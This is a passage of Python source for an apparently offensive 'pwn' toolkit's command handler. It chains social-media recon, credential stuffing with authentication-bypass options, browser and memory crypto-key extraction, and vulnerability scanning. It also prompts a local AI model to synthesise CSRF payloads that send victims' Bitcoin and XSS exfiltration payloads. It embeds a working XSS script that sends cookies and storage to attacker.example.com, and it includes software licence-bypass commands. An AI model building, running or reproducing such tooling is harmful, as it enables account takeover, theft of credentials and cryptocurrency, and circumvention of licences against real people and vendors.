        print(f"{Fore.GREEN}[*] Initializing Code Transformer to encode data...{Style.RESET_ALL}\n")
        if args.type == 'url':
            encoded_string = urllib.parse.quote(args.data, safe='')
            result = {"input": args.data, "encoded": encoded_string, "format": "url"}
        else:
            transformer = CodeTransformer()
            method = getattr(transformer, f"text_to_{args.type}", None) or getattr(transformer, f"{args.type}_encode", None)
            if method:
                result = method(args.data)
            else:
                result = {"error": "Invalid encode type"}
        print(json.dumps(result, indent=2))

    elif args.command == 'hash':
        print(f"{Fore.GREEN}[*] Initializing Code Transformer to hash data...{Style.RESET_ALL}\n")
        transformer = CodeTransformer()
        result = transformer.calculate_hash(args.data, args.algorithm)
        print(json.dumps(result, indent=2))

    elif args.command == 'scrape':
        if not SOCIAL_MEDIA_SCRAPER_AVAILABLE:
            print(f"{Fore.RED}[!] Social Media Scraper module not available. Please check installation.{Style.RESET_ALL}")
            return

        print(f"{Fore.GREEN}[*] Initializing Social Media Scraper within Toolkit context...{Style.RESET_ALL}\n")

        async def run_scrape():
            # The toolkit's main function has already enabled stealth mode if --stealth was used.
            # The scraper will inherit this stealthy environment.
            scraper = SocialMediaScraper(
                depth=args.depth,
                stealth=args.stealth, # Pass the flag for internal logic
                ai_provider=args.ai_provider
            )

            # Run scraping tasks based on provided arguments
            if args.username:
                usernames = [u.strip() for u in args.username.split(',')]
                for username in usernames:
                    await scraper.scrape_username(username)
            if args.email:
                scraper.target = args.email
                await scraper.harvest_email()
            if args.url:
                await scraper.scrape_url(args.url)

            # Finalize and save all collected results
            await scraper.finalize()
            scraper.cleanup()

        if SocialMediaScraper:
            asyncio.run(run_scrape())
        else:
            print(f"{Fore.RED}[!] social_scraper_main not available{Style.RESET_ALL}")

    elif args.command == 'stuff':
        if not CREDENTIAL_STUFFER_AVAILABLE:
            print(f"{Fore.RED}[!] Credential Stuffer module not available. Please check the installation.{Style.RESET_ALL}")
            return

        print(f"{Fore.GREEN}[*] Initializing Credential Stuffer for: {args.target_url}{Style.RESET_ALL}\n")

        # Prepare kwargs for the credential_stuff function
        kwargs = {
            'target_url': args.target_url,
            'harvest_file': args.harvest_file or args.creds_file,
            'usernames': args.usernames,
            'passwords': args.passwords,
            'workers': args.workers,
            'proxy_list': args.proxy_list,
            'enable_2fa_bypass': args.enable_2fa_bypass,
            'enable_oauth_bypass': args.enable_oauth_bypass,
            'enable_saml_bypass': args.enable_saml_bypass,
            'enable_oidc_bypass': args.enable_oidc_bypass,
            'stealth': args.stealth
        }
        asyncio.run(credential_stuff(**kwargs))

    elif args.command == 'pwn':
        # Handle market-scan mode without requiring target
        if args.market_scan:
            if not args.symbol or not args.exchanges:
                print(f"{Fore.RED}[!] Error: --market-scan requires --symbol and --exchanges{Style.RESET_ALL}")
                return
            # Run market analysis directly
            async def run_market_analysis():
                try:
                    from plugins.crypto_master import CryptoMasterEngine
                    crypto_engine = CryptoMasterEngine()
                    
                    # 1. Arbitrage Scan
                    print(f"{Fore.CYAN}[*] Scanning for arbitrage opportunities for {args.symbol} on {', '.join(args.exchanges)}...{Style.RESET_ALL}")
                    opportunities = await crypto_engine.detect_arbitrage(args.symbol, args.exchanges)
                    if opportunities:
                        print(f"{Fore.GREEN}[+] Found {len(opportunities)} arbitrage opportunities!{Style.RESET_ALL}")
                        for opp in opportunities[:5]:  # Show top 5
                            print(f"    - Buy on {opp['buy_exchange']} at ${opp['buy_price']:.2f}, Sell on {opp['sell_exchange']} at ${opp['sell_price']:.2f} (Profit: {opp['profit_percent']:.2f}%)")
                    else:
                        print(f"{Fore.YELLOW}[!] No arbitrage opportunities found above threshold{Style.RESET_ALL}")
                    
                    # 2. Pump-and-Dump Scan
                    if args.exchanges:
                        print(f"\n{Fore.CYAN}[*] Scanning for pump-and-dump schemes for {args.symbol} on {args.exchanges[0]}...{Style.RESET_ALL}")
                        pump_result = await crypto_engine.detect_pump_and_dump(args.symbol, args.exchanges[0])
                        if pump_result and pump_result.get('is_pump_dump'):
                            print(f"{Fore.RED}[!] Pump-and-dump scheme detected! Risk score: {pump_result.get('risk_score', 0)}/100{Style.RESET_ALL}")
                except ImportError:
                    print(f"{Fore.RED}[!] crypto_master plugin not available or failed to load.{Style.RESET_ALL}")
                except Exception as e:
                    print(f"{Fore.RED}[!] Market analysis failed: {e}{Style.RESET_ALL}")
                    import traceback
                    traceback.print_exc()
            
            asyncio.run(run_market_analysis())
            return
        
        # Regular pwn workflow requires target
        if not args.target:
            print(f"{Fore.RED}[!] Error: 'target' argument is required (or use --market-scan for market analysis){Style.RESET_ALL}")
            return
        
        print(f"{Fore.RED}{Style.BRIGHT}[*] INITIALIZING PWNAGE WORKFLOW AGAINST: {args.target}{Style.RESET_ALL}")
        print(f"{Fore.RED}{Style.BRIGHT}{'='*60}{Style.RESET_ALL}")

        # --- Phase 1: Reconnaissance (Social Media Scraper) ---
        print(f"\n{Fore.CYAN}--- PHASE 1: RECONNAISSANCE ---{Style.RESET_ALL}")
        
        async def run_recon():
            target_type = 'url' if re.match(r'https?://', args.target) else 'email' if '@' in args.target else 'username'
            
            scraper = SocialMediaScraper(
                target_url=args.target if target_type == 'url' else "",
                depth=3, # Limited depth for a focused recon
                fast_mode=True,
            )

            if target_type == 'username':
                await scraper.scrape_social_media(args.target)
            elif target_type == 'email':
                await scraper.scrape_by_email(args.target)
            else: # url
                await scraper.scrape_website(args.target)
            
            scraper.print_summary()
            results_file = scraper.save_results()
            
            # --- Phase 1.5: Crypto Extraction (NEW) ---
            print(f"\n{Fore.YELLOW}--- PHASE 1.5: CRYPTO EXTRACTION ---{Style.RESET_ALL}")
            if 'crypto_master' in plugin_manager.plugins and plugin_manager.plugins['crypto_master']:
                try:
                    from plugins.crypto_master import CryptoMasterEngine
                    crypto_engine = CryptoMasterEngine()
                    
                    # Run a full, aggressive extraction
                    print(f"{Fore.YELLOW}[*] Running aggressive crypto extraction...{Style.RESET_ALL}")
                    browser_keys = await crypto_engine.extract_browser_keys()
                    seeds = await crypto_engine.extract_localstorage_seeds()
                    memory_keys = await crypto_engine.scan_process_memory()
                    
                    total_found = len(browser_keys) + len(seeds) + len(memory_keys)
                    if total_found > 0:
                        print(f"{Fore.GREEN}[+] Found {total_found} potential crypto keys/seeds from browsers and memory.{Style.RESET_ALL}")
                except Exception as e:
                    print(f"{Fore.YELLOW}[!] Crypto extraction failed: {e}{Style.RESET_ALL}")
            else:
                print(f"{Fore.YELLOW}[!] crypto_master plugin not found. Skipping crypto extraction.{Style.RESET_ALL}")

            print(f"{Fore.GREEN}[+] Reconnaissance complete. Results saved.{Style.RESET_ALL}")
            
            print(f"\n{Fore.CYAN}--- Generating targeted password list... ---{Style.RESET_ALL}")
            scraper.generate_password_list(results_file)
            print(f"{Fore.GREEN}[+] Password list generated.{Style.RESET_ALL}")

            # --- NEW: Phase 1.8: Credential Stuffing ---
            if args.stuff_url:
                print(f"\n{Fore.YELLOW}--- PHASE 1.8: CREDENTIAL STUFFING ---{Style.RESET_ALL}")
                print(f"{Fore.CYAN}[*] Initiating credential stuffing against: {args.stuff_url}{Style.RESET_ALL}")

                # Find the latest harvest report to use for stuffing
                import glob
                harvest_reports = sorted(
                    glob.glob("pull_reports/email_harvest_*.json") +
                    glob.glob("pull_reports/username_harvest_*.json") +
                    glob.glob("pull_reports/harvest_*.json"),
                    key=os.path.getmtime, reverse=True
                )

                if not harvest_reports:
                    print(f"{Fore.RED}[!] No harvest report found. Cannot perform credential stuffing.{Style.RESET_ALL}")
                else:
                    latest_harvest_file = harvest_reports[0]
                    print(f"{Fore.CYAN}[*] Using harvest file: {latest_harvest_file}{Style.RESET_ALL}")
                    # Call the credential_stuff function from the dedicated module
                    if credential_stuff:
                        await credential_stuff(target_url=args.stuff_url, harvest_file=latest_harvest_file, workers=args.stuff_workers, proxy_list=args.stuff_proxies, stealth=args.stealth)
                    else:
                        print(f"{Fore.RED}[!] credential_stuff not available{Style.RESET_ALL}")
            
            # --- NEW: Phase 1.7: Market Analysis (from crypto_master) ---
            if args.market_scan:
                print(f"\n{Fore.YELLOW}--- PHASE 1.7: MARKET ANALYSIS ---{Style.RESET_ALL}")
                if 'crypto_master' in plugin_manager.plugins and plugin_manager.plugins['crypto_master'] and args.symbol and args.exchanges:
                    try:
                        from plugins.crypto_master import CryptoMasterEngine
                        crypto_engine = CryptoMasterEngine()
                        
                        # 1. Arbitrage Scan
                        print(f"{Fore.CYAN}[*] Scanning for arbitrage opportunities for {args.symbol} on {', '.join(args.exchanges)}...{Style.RESET_ALL}")
                        opportunities = await crypto_engine.detect_arbitrage(args.symbol, args.exchanges)
                        if opportunities:
                            print(f"{Fore.GREEN}[+] Found {len(opportunities)} arbitrage opportunities!{Style.RESET_ALL}")
                            for opp in opportunities[:2]: # Show top 2
                                print(f"    - Buy on {opp['buy_exchange']} at ${opp['buy_price']:.2f}, Sell on {opp['sell_exchange']} at ${opp['sell_price']:.2f} (Profit: {opp['profit_percent']:.2f}%)")
                        
                        # 2. Pump-and-Dump Scan
                        print(f"\n{Fore.CYAN}[*] Scanning for pump-and-dump schemes for {args.symbol} on {args.exchanges[0]}...{Style.RESET_ALL}")
                        pump_result = await crypto_engine.detect_pump_and_dump(args.symbol, args.exchanges[0])
                        if pump_result and pump_result.get('is_pump_dump'):
                            print(f"{Fore.RED}[!] Pump-and-dump scheme detected! Risk score: {pump_result.get('risk_score', 0)}/100{Style.RESET_ALL}")
                    except Exception as e:
                        print(f"{Fore.YELLOW}[!] Market analysis failed: {e}{Style.RESET_ALL}")

        asyncio.run(run_recon())

        if args.recon_only:
            print(f"\n{Fore.GREEN}Reconnaissance phase complete. Exiting as requested.{Style.RESET_ALL}")
            return

        if args.recon_only:
            print(f"\n{Fore.GREEN}Reconnaissance phase complete. Exiting as requested.{Style.RESET_ALL}")
            print(f"\n{Fore.GREEN}Reconnaissance phase complete. Exiting as requested by --recon-only flag.{Style.RESET_ALL}")

        # --- Phase 2: Vulnerability Scanning (OSINT-Informed) ---
        print(f"\n{Fore.CYAN}--- PHASE 2: OSINT-INFORMED VULNERABILITY SCANNING ---{Style.RESET_ALL}")
        
        async def run_vuln_scans():
            is_url = re.match(r'https?://', args.target)
            if not is_url:
                print(f"{Fore.YELLOW}[-] Target is not a URL. Skipping web vulnerability and crypto scans.{Style.RESET_ALL}")
                return

            # Load OSINT data from Phase 1 to inform vulnerability scanning
            osint_context = {}
            import glob
            scraper_files = glob.glob("pull_reports/social_scrape_*.json")
            if scraper_files:
                latest_scrape = max(scraper_files, key=os.path.getctime)
                with open(latest_scrape, 'r') as f:
                    scrape_data = json.load(f)
                    # Extract emails, usernames, keywords for OSINT context
                    osint_context = {
                        'emails': scrape_data.get('emails', []),
                        'usernames': scrape_data.get('usernames', []),
                        'keywords': [k.get('keyword', '') if isinstance(k, dict) else k for k in scrape_data.get('keywords', [])],
                        'bitcoin_addresses': [k.get('bitcoin_address', '') for k in scrape_data.get('crypto_addresses', []) if isinstance(k, dict)]
                    }
                    print(f"{Fore.GREEN}[+] Loaded OSINT context: {len(osint_context['emails'])} emails, {len(osint_context['usernames'])} usernames{Style.RESET_ALL}")

            # Run Web Vulnerability Scanner with OSINT context
            print(f"\n{Fore.MAGENTA}[*] Running Web Vulnerability Scanner (OSINT-Informed)...{Style.RESET_ALL}")
            web_scanner = WebVulnerabilityScanner(args.target, stealth_mode=True, osint_context=osint_context)
            await web_scanner.scan()

            # --- NEW: Run Crypto Master Tool if available ---
            if ENHANCED_CRYPTO_AVAILABLE:
                print(f"\n{Fore.MAGENTA}[*] Running Crypto Master Tool...{Style.RESET_ALL}")
                # Call the main function from the crypto tool module
                sys.argv = ['enhanced_crypto_master_tool_2.py', '--target-url', args.target, '--quick-scan']
                await crypto_main()
            else:
                print(f"{Fore.YELLOW}[!] EnhancedCryptoMasterTool not available. Skipping crypto scan.{Style.RESET_ALL}")

        asyncio.run(run_vuln_scans())
        print(f"{Fore.GREEN}[+] Vulnerability scanning complete.{Style.RESET_ALL}")

        # --- Phase 3: AI Vulnerability Fusion and Prioritization ---
        print(f"\n{Fore.CYAN}--- PHASE 3: AI VULNERABILITY FUSION & PRIORITIZATION ---{Style.RESET_ALL}")
        
        async def run_ai_fusion():
            is_url = re.match(r'https?://', args.target)
            if not is_url:
                print(f"{Fore.YELLOW}[-] AI fusion requires URL target. Skipping.{Style.RESET_ALL}")
                return {}
            
            # Collect all vulnerability data
            fusion_data = {
                'target_url': args.target,
                'vulnerabilities': [],
                'exposed_emails': [],
                'keywords': [],
                'api_keys': [],
                'timestamp': datetime.now().isoformat()
            }
            
            # Load web scanner results if available
            import glob
            web_vuln_files = glob.glob("pull_reports/web_vuln_scan_*.json")
            if web_vuln_files:
                latest_web_vuln = max(web_vuln_files, key=os.path.getctime)
                with open(latest_web_vuln, 'r') as f:
                    web_data = json.load(f)
                    fusion_data['vulnerabilities'].extend(web_data.get('vulnerabilities', []))
            
            # Load crypto tool results if available
            crypto_report_files = glob.glob("pull_reports/crypto_scan_*.json")
            if crypto_report_files:
                latest_crypto = max(crypto_report_files, key=os.path.getctime)
                with open(latest_crypto, 'r') as f:
                    crypto_data = json.load(f)
                    fusion_data['vulnerabilities'].extend(crypto_data.get('vulnerabilities', []))
            
            # Load OSINT data from social media scraper
            scraper_files = glob.glob("pull_reports/social_scrape_*.json")
            if scraper_files:
                latest_scrape = max(scraper_files, key=os.path.getctime)
                with open(latest_scrape, 'r') as f:
                    scrape_data = json.load(f)
                    fusion_data['exposed_emails'].extend(scrape_data.get('emails', []))
                    fusion_data['keywords'].extend([k.get('keyword', '') for k in scrape_data.get('keywords', []) if isinstance(k, dict)])
                    fusion_data['keywords'].extend(scrape_data.get('keywords', []) if isinstance(scrape_data.get('keywords', [0]), str) else [])
                    fusion_data['api_keys'].extend([k.get('key', '') for k in scrape_data.get('api_keys', []) if isinstance(k, dict)])
            
            # Feed to Universal App Analyzer's AI for vulnerability scoring
            print(f"{Fore.MAGENTA}[*] Feeding {len(fusion_data['vulnerabilities'])} vulnerabilities to AI for analysis...{Style.RESET_ALL}")
            
            # Create a temporary analysis target to use the AI
            analyzer = UniversalAppAnalyzer(args.target, "ai_fusion_report", args)
            
            if analyzer.ollama_available and analyzer.model_name:
                # Build comprehensive prompt for AI
                # Enhanced prompt with OSINT-to-exploit correlation
                bitcoin_addresses = fusion_data.get('bitcoin_addresses', [])
                fusion_prompt = f"""You are a cybersecurity expert analyzing vulnerability scan results combined with OSINT data. Your task is to create an AI-driven exploit chain that correlates vulnerabilities with exposed personal information.

Vulnerabilities Found: {json.dumps(fusion_data['vulnerabilities'], indent=2)}
Exposed Emails: {json.dumps(fusion_data['exposed_emails'], indent=2)}
Keywords Found: {json.dumps(fusion_data['keywords'], indent=2)}
Bitcoin Addresses: {json.dumps(bitcoin_addresses, indent=2)}
API Keys Found: {len(fusion_data['api_keys'])} keys discovered

CRITICAL TASK - AI-DRIVEN EXPLOIT SYNTHESIS:
1. If a CSRF vulnerability is found AND a Bitcoin address was discovered, generate a malicious CSRF payload that targets the victim's account to send BTC to the exposed attacker address.
2. If a reflected XSS is found AND an exposed email exists, create an XSS payload that exfiltrates localStorage/sessionStorage/cookies and sends them to a controlled server.
3. If an XSS + exposed username/email combination exists, prioritize URLs containing the username/email for testing (e.g., example.com/profile?user=john.doe).
4. Correlate low-severity vulnerabilities with OSINT data to create high-severity chained exploits.

Generate a targeted exploit payload that combines the vulnerability type with the OSINT data. For example:
- CSRF + Bitcoin: Create a form that sends BTC from victim's wallet
- XSS + Email: Create payload that steals session tokens and sends to attacker email
- XSS + Username: Target URLs like /profile?user=exposed_username

Respond with ONLY a valid JSON object in this exact format:
{{
    "high_priority_target_url": "https://example.com/vulnerable-endpoint",
    "exploit_vector": "CSRF-Bitcoin Chain" or "XSS-SessionExfil Chain" or "XSS-OSINT Chain",
    "confidence": 0.95,
    "exploit_payload": "<specific payload that combines vulnerability + OSINT data>",
    "rationale": "Detailed explanation of the AI-driven correlation between vulnerability and OSINT data",
    "attack_chain": [
        {{"step": 1, "phase": "Recon", "description": "OSINT found email: victim@example.com"}},
        {{"step": 2, "phase": "Vulnerability", "description": "Scanner found XSS at /profile?email=victim@example.com"}},
        {{"step": 3, "phase": "Exploit", "description": "XSS payload exfiltrates session token to attacker server"}},
        {{"step": 4, "phase": "Compromise", "description": "Attacker uses stolen session to access victim account"}}
    ]
}}
"""
                
                # --- NEW: Use the analyzer's analyze_with_ai method ---
                ai_response = analyzer.analyze_with_ai(json.dumps(fusion_data), fusion_prompt)
                
                if ai_response:
                    # Try to extract JSON from AI response
                    try:
                        # Clean up response - remove markdown code blocks if present
                        cleaned_response = ai_response.strip()
                        if '```json' in cleaned_response:
                            cleaned_response = cleaned_response.split('```json')[1].split('```')[0].strip()
                        elif '```' in cleaned_response:
                            cleaned_response = cleaned_response.split('```')[1].split('```')[0].strip()
                        
                        fusion_result = json.loads(cleaned_response)
                        
                        # Save unified report
                        output_dir = Path("pull_reports")
                        output_dir.mkdir(exist_ok=True)
                        fusion_report = output_dir / f"ai_fusion_report_{int(time.time())}.json"
                        
                        with open(fusion_report, 'w') as f:
                            json.dump(fusion_result, f, indent=2)
                        
                        print(f"\n{Fore.GREEN}{'='*60}")
                        print(f"AI VULNERABILITY PRIORITIZATION COMPLETE")
                        print(f"{'='*60}{Style.RESET_ALL}")
                        print(f"{Fore.CYAN}Exploit Vector:{Style.RESET_ALL} {fusion_result.get('exploit_vector', 'N/A')}")
                        print(f"{Fore.CYAN}Confidence:{Style.RESET_ALL} {fusion_result.get('confidence', 0.0):.2%}")
                        print(f"{Fore.CYAN}Exploit Payload:{Style.RESET_ALL} {fusion_result.get('exploit_payload', 'N/A')[:100]}...")
                        print(f"{Fore.CYAN}Report saved to:{Style.RESET_ALL} {fusion_report}")
                        print(f"{Fore.GREEN}{'='*60}{Style.RESET_ALL}\n")
                        
                        return fusion_result
                    except json.JSONDecodeError as e:
                        print(f"{Fore.YELLOW}[!] AI returned a non-JSON response. Raw response:{Style.RESET_ALL}\n{ai_response[:500]}")
                        return {}
                else:
                    print(f"{Fore.YELLOW}[!] AI analysis returned no results.{Style.RESET_ALL}")
                    return {}
            else:
                print(f"{Fore.YELLOW}[!] Ollama not available. Skipping AI fusion.{Style.RESET_ALL}")
                return {}
        
        fusion_result = asyncio.run(run_ai_fusion())
        
        # Store fusion result with attack chain for final report
        fusion_data = {} # Initialize fusion_data to avoid UnboundLocalError
        attack_chain_nodes = []
        if fusion_result and fusion_result.get('attack_chain'):
            attack_chain_nodes = fusion_result.get('attack_chain', [])
        elif fusion_result:
            # Build attack chain from fusion result if not provided by AI
            attack_chain_nodes = [
                {"step": 1, "phase": "Recon", "description": f"OSINT found {len(fusion_data.get('exposed_emails', []))} emails"},
                {"step": 2, "phase": "Vulnerability", "description": f"Found {len(fusion_data.get('vulnerabilities', []))} vulnerabilities"},
                {"step": 3, "phase": "AI Synthesis", "description": f"AI prioritized: {fusion_result.get('exploit_vector', 'N/A')}"},
                {"step": 4, "phase": "Compromise", "description": "Recommended exploit vector identified"}
            ]
        
        # --- Phase 4: Unified Exploit Chaining ---
        if args.full and fusion_result and fusion_result.get('exploit_vector'):
            print(f"\n{Fore.CYAN}--- PHASE 4: UNIFIED EXPLOIT CHAIN CONSTRUCTION ---{Style.RESET_ALL}")
            
            async def construct_exploit_chain():
                # Load all collected data
                import glob
                scraper_files = glob.glob("pull_reports/social_scrape_*.json")
                web_vuln_files = glob.glob("pull_reports/web_vuln_scan_*.json")
                
                exposed_emails = []
                xss_vulnerabilities = []
                
                # Get exposed emails from OSINT
                if scraper_files:
                    latest_scrape = max(scraper_files, key=os.path.getctime)
                    with open(latest_scrape, 'r') as f:
                        scrape_data = json.load(f)
                        exposed_emails = [e.get('email', '') if isinstance(e, dict) else e for e in scrape_data.get('emails', [])]
                
                # Get XSS vulnerabilities
                if web_vuln_files:
                    latest_web_vuln = max(web_vuln_files, key=os.path.getctime)
                    with open(latest_web_vuln, 'r') as f:
                        web_data = json.load(f)
                        xss_vulnerabilities = [v for v in web_data.get('vulnerabilities', []) if 'XSS' in v.get('type', '')]
                
                # Chain: XSS + OSINT → PoC Payload
                if xss_vulnerabilities and exposed_emails:
                    print(f"{Fore.MAGENTA}[*] Constructing exploit chain: XSS + OSINT → Session Token Exfiltration{Style.RESET_ALL}")
                    
                    # Get most exposed email
                    primary_target_email = exposed_emails[0] if exposed_emails else "target@example.com"
                    
                    # Get first XSS vulnerability
                    xss_vuln = xss_vulnerabilities[0]
                    target_url = xss_vuln.get('url', args.target)
                    
                    # Construct PoC XSS payload for Local Storage exfiltration
                    poc_payload = f"""<script>
// XSS Payload: Exfiltrate Local Storage Session Token
// Target: {primary_target_email}
// Vulnerability: {xss_vuln.get('type', 'XSS')} at {target_url}

(function() {{
    // Extract all localStorage data
    var stolen_data = {{
        'localStorage': {{}},
        'sessionStorage': {{}},
        'cookies': document.cookie,
        'timestamp': new Date().toISOString(),
        'target_email': '{primary_target_email}',
        'vulnerable_url': '{target_url}'
    }};
    
    // Collect localStorage
    for (var i = 0; i < localStorage.length; i++) {{
        var key = localStorage.key(i);
        stolen_data.localStorage[key] = localStorage.getItem(key);
    }}
    
    // Collect sessionStorage
    for (var i = 0; i < sessionStorage.length; i++) {{
        var key = sessionStorage.key(i);
        stolen_data.sessionStorage[key] = sessionStorage.getItem(key);
    }}
    
    // Exfiltrate to attacker server
    var exfil_url = 'https://attacker.example.com/exfil?data=' + encodeURIComponent(JSON.stringify(stolen_data));
    
    // Use multiple exfiltration methods
    fetch(exfil_url, {{method: 'GET', mode: 'no-cors'}}).catch(function() {{
        // Fallback: Image beacon
        var img = new Image();
        img.src = exfil_url;
    }});
    
    // Also log to console (for PoC demonstration)
    console.log('[XSS PoC] Stolen Data:', stolen_data);
}})();
</script>"""
                    
                    # Save PoC payload
                    output_dir = Path("pull_reports")
                    output_dir.mkdir(exist_ok=True)
                    poc_file = output_dir / f"xss_poc_payload_{int(time.time())}.html"
                    
                    poc_html = f"""<!DOCTYPE html>
<html>
<head>
    <title>XSS Proof of Concept - Session Token Exfiltration</title>
    <meta charset="UTF-8">
</head>
<body>
    <h1>XSS PoC: Local Storage Exfiltration</h1>
    <p><strong>Target Email:</strong> {primary_target_email}</p>
    <p><strong>Vulnerable URL:</strong> {target_url}</p>
    <p><strong>Vulnerability Type:</strong> {xss_vuln.get('type', 'XSS')}</p>
    <p><strong>Original XSS Payload:</strong> {xss_vuln.get('payload', 'N/A')}</p>
    
    <hr>
    <h2>Proof of Concept Payload:</h2>
    <pre style="background: #f0f0f0; padding: 10px; overflow-x: auto;">{poc_payload}</pre>
    
    <hr>
    <h2>Attack Chain Summary:</h2>
    <ol>
        <li><strong>OSINT:</strong> Identified target email ({primary_target_email}) via social media scraping</li>
        <li><strong>Vulnerability Discovery:</strong> Found {xss_vuln.get('type', 'XSS')} at {target_url}</li>
        <li><strong>Payload Construction:</strong> Created XSS payload to exfiltrate Local Storage session tokens</li>
        <li><strong>Exploitation:</strong> Payload extracts all localStorage, sessionStorage, and cookies</li>
        <li><strong>Exfiltration:</strong> Data sent to attacker-controlled server via fetch() and image beacon</li>
    </ol>
    
    <hr>
    <p><em>This is a proof-of-concept for security research purposes only.</em></p>
</body>
</html>"""
                    
                    with open(poc_file, 'w', encoding='utf-8') as f:
                        f.write(poc_html)
                    
                    print(f"\n{Fore.GREEN}{'='*60}")
                    print(f"EXPLOIT CHAIN CONSTRUCTION COMPLETE")
                    print(f"{'='*60}{Style.RESET_ALL}")
                    print(f"{Fore.CYAN}Attack Chain:{Style.RESET_ALL}")
                    print(f"  1. OSINT → Target: {primary_target_email}")
                    print(f"  2. Vulnerability → {xss_vuln.get('type', 'XSS')} at {target_url}")
                    print(f"  3. Payload → Local Storage Session Token Exfiltration")
                    print(f"  4. PoC File → {poc_file}")
                    print(f"{Fore.GREEN}{'='*60}{Style.RESET_ALL}\n")
                    
                    # Generate interactive visualization if rich is available
                    if RICH_AVAILABLE:
                        generate_attack_chain_visualization({
                            'osint_target': primary_target_email,
                            'vulnerability': xss_vuln.get('type'),
                            'target_url': target_url,
                            'payload_file': str(poc_file)
                        })
                    
                    return {
                        'attack_chain': {
                            'osint_target': primary_target_email,
                            'vulnerability': xss_vuln.get('type'),
                            'target_url': target_url,
                            'payload': poc_payload[:200] + "...",
                            'poc_file': str(poc_file)
                        }
                    }
                else:
                    print(f"{Fore.YELLOW}[!] Cannot construct exploit chain: Missing XSS vulnerabilities or exposed emails{Style.RESET_ALL}")
                    return {}
            
            exploit_result = asyncio.run(construct_exploit_chain())
            
            # --- Final Phase: Enhanced Attack Flow Graph Report ---
            print(f"\n{Fore.CYAN}--- FINAL PHASE: ATTACK FLOW GRAPH GENERATION ---{Style.RESET_ALL}")
            
            # Build comprehensive final report with attack chain
            final_report = {
                'target': args.target,
                'timestamp': datetime.now().isoformat(),
                'attack_chain': attack_chain_nodes,
                'osint_data': {
                    'emails': fusion_data.get('exposed_emails', []),
                    'usernames': fusion_data.get('usernames', []),
                    'keywords': fusion_data.get('keywords', [])
                },
                'vulnerabilities': fusion_data.get('vulnerabilities', []),
                'ai_fusion': fusion_result,
                'exploit_result': exploit_result,
                'recommended_vector': fusion_result.get('exploit_vector', 'N/A') if fusion_result else 'N/A'
            }
            
            # Save final report
            output_dir = Path("pull_reports")
            output_dir.mkdir(exist_ok=True)
            final_report_file = output_dir / f"pwn_attack_flow_{int(time.time())}.json"
            
            with open(final_report_file, 'w') as f:
                json.dump(final_report, f, indent=2)
            
            print(f"\n{Fore.GREEN}{'='*60}")
            print(f"FINAL ATTACK FLOW REPORT GENERATED")
            print(f"{'='*60}{Style.RESET_ALL}")
            print(f"{Fore.CYAN}Attack Flow Graph:{Style.RESET_ALL}")
            
            # Display attack chain as text graph
            for node in attack_chain_nodes:
                phase_icon = "📡" if node.get('phase') == 'Recon' else "🔓" if node.get('phase') == 'Vulnerability' else "🧠" if node.get('phase') == 'AI Synthesis' else "💣"
                print(f"  {phase_icon} Node {node.get('step', '?')} ({node.get('phase', 'Unknown')}): {node.get('description', 'N/A')}")
            
            print(f"\n{Fore.CYAN}Recommended Exploit Vector:{Style.RESET_ALL} {final_report['recommended_vector']}")
            print(f"{Fore.CYAN}Report saved to:{Style.RESET_ALL} {final_report_file}")
            
            # Generate enhanced visualization if rich is available
            if RICH_AVAILABLE and fusion_result:
                generate_final_report_graph(final_report)
            
            print(f"{Fore.GREEN}{'='*60}{Style.RESET_ALL}\n")

    elif args.command == 'scan_all':
        print(f"{Fore.GREEN}[*] Initializing Enhanced License Scanner for system-wide scan...{Style.RESET_ALL}\n")
        scanner = EnhancedLicenseScanner(timeout=args.timeout)
        results = scanner.scan_all(max_workers=args.workers)
        scanner.print_summary(results)
        scanner.save(results, args.output)
        print(f"\n{Fore.GREEN}[+] System-wide scan complete.{Style.RESET_ALL}")

    elif args.command == 'tamper':
        print(f"{Fore.GREEN}[*] Initializing Tamper Detection Engine for: {args.target}{Style.RESET_ALL}\n")
        tamper_engine = TamperDetectionEngine(app_path=args.target, output_dir=args.output)
        analysis_results = tamper_engine.analyze_application()
        # The engine already prints a summary and saves the report.
        # We can add more summary logic here if needed.
    
    elif args.command == 'show_technique':
        technique = BYPASS_TECHNIQUES.get(args.technique)
        if technique:
            if RICH_AVAILABLE:
                console.print(Panel.fit(
                    f"[bold cyan]{technique['title']}[/bold cyan]",
                    border_style="cyan"
                ))
                console.print(f"\n[bold]Description:[/bold]\n{technique['description']}")
                console.print(f"\n[bold]Code Example:[/bold]")
                console.print(f"[dim]{technique['code']}[/dim]")
                console.print(f"\n[bold yellow]Impact:[/bold yellow] {technique['impact']}")
                console.print(f"\n[bold red]Mitigation:[/bold red] {technique['mitigation']}")
            else:
                print(f"\n{Fore.CYAN}{technique['title']}{Style.RESET_ALL}")
                print(f"\n{technique['description']}")
                print(f"\n{Fore.YELLOW}Code Example:{Style.RESET_ALL}")
                print(technique['code'])
                print(f"\n{Fore.YELLOW}Impact:{Style.RESET_ALL} {technique['impact']}")
                print(f"\n{Fore.RED}Mitigation:{Style.RESET_ALL} {technique['mitigation']}")
    
    elif args.command == 'unified_bypass':
        print(f"{Fore.MAGENTA}[UNIFIED] Starting unified vendor bypass for: {args.vendor}{Style.RESET_ALL}")
        
        # Step 1: Analyze vendor with UniversalAppAnalyzer
        analyzer = UniversalAppAnalyzer(
            target_path=args.target or "C:\\",
            output_dir="vendor_analysis",
            args=args
        )
        
        print(f"{Fore.CYAN}[*] Step 1: Analyzing vendor patterns from binary...{Style.RESET_ALL}")
        analyzer_results = analyzer.analyze_vendor(
            vendor_name=args.vendor,
            exe_path=args.exe,
            app_path=args.apk # Use --apk for app_path
        )
        
        inferred_profile = analyzer_results.get('inferred_profile', {})
        if not inferred_profile:
            print(f"{Fore.YELLOW}[!] No profile inferred. Continuing with generic patterns...{Style.RESET_ALL}")
        
        # Step 2: Initialize bypass tool and integrate profile
        print(f"{Fore.CYAN}[*] Step 2: Initializing bypass tool with inferred profile...{Style.RESET_ALL}")
        bypass_tool = UniversalLicenseBypass(target_path=args.target, stealth_mode=True)
        bypass_tool.integrate_analyzer_profile(analyzer_results)
        
        # Step 3: Scan for license files with updated patterns
        print(f"{Fore.CYAN}[*] Step 3: Scanning for license files using inferred patterns...{Style.RESET_ALL}")
        license_files = bypass_tool.scan_for_license_files()
        
        # Step 4: Generate bypass methods and exploit kit
        print(f"{Fore.CYAN}[*] Step 4: Generating combined exploit kit (Local + Web)...{Style.RESET_ALL}")
        bypass_results = {
            'license_files': license_files,
            'inferred_profile': inferred_profile,
            'bypass_methods': bypass_tool.generate_bypass_methods(license_files[0] if license_files else {})
        }
        bypass_tool.results = bypass_results
